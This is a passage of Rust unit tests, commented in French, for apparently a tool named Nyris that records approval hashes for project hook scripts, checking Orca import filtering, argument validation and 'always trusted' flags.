        assert!(is_trusted(&projects.db(), "c", "c", GIT_CHECKOUT, &h));
        assert_eq!(
            projects.db().checkouts().unwrap()[0].always_trusted_at,
            None
        );
    }

    /// Une entrée d'Orca qui porterait une sorte `git-checkout` n'apprend rien à Nyris.
    #[test]
    fn orca_import_never_yields_git_checkout() {
        let entry = serde_json::json!({
            "git-checkout": { "contentHash": "g1", "approvedAt": 5 },
            "setup": { "contentHash": "s1", "approvedAt": 5 },
        });
        let import = Known::default().learn("c", &entry, true).unwrap();
        assert!(
            import
                .hashes
                .iter()
                .all(|(kind, _, _)| *kind != GIT_CHECKOUT)
        );
        assert_eq!(import.hashes.len(), 1);
        let only = serde_json::json!({ "git-checkout": { "contentHash": "g1", "approvedAt": 5 } });
        assert!(Known::default().learn("c", &only, true).is_none());
    }

    #[tokio::test]
    async fn hook_trust_request() {
        let dir = tempfile::tempdir().unwrap();
        let projects = project(dir.path(), "git", dir.path());
        let ctx = ctx(&projects, dir.path());
        let h = hash("make");
        let req = |file: &str, kind: &str, hash: &str, always| v1::HookTrust {
            project_id: "p".into(),
            file: file.into(),
            kind: kind.into(),
            hash: hash.into(),
            always,
        };
        for (file, kind, hash) in [
            ("package.json", "setup", h.as_str()),
            ("orca.yaml", "all", &h),
            ("orca.yaml", "setup", ""),
            ("orca.yaml", "setup", &h.to_uppercase()),
        ] {
            let e = approve(&ctx, req(file, kind, hash, true))
                .await
                .unwrap_err();
            assert_eq!(e.code, "invalid_argument", "{file} {kind} {hash}");
        }
        let unknown = approve(&ctx, v1::HookTrust::default());
        let unknown = unknown.await.unwrap_err();
        assert_eq!(unknown.code, "unknown_project");
        let always = || projects.db().checkouts().unwrap()[0].always_trusted_at;
        assert_eq!(always(), None);

        let mut events = projects.events();
        approve(&ctx, req("orca.yaml", "archive", &h, false))
            .await
            .unwrap();
        assert!(events.try_recv().is_ok(), "ProjectsChanged attendu");
        assert_eq!(always(), None);
        let hashes = projects.db().trust_hashes("c", "orca.yaml", "archive");
        assert_eq!(hashes.unwrap(), [h.as_str()]);
        approve(&ctx, req("nyris.yaml", "setup", &h, true))
            .await
            .unwrap();
        assert!(always().is_some());
    }
}
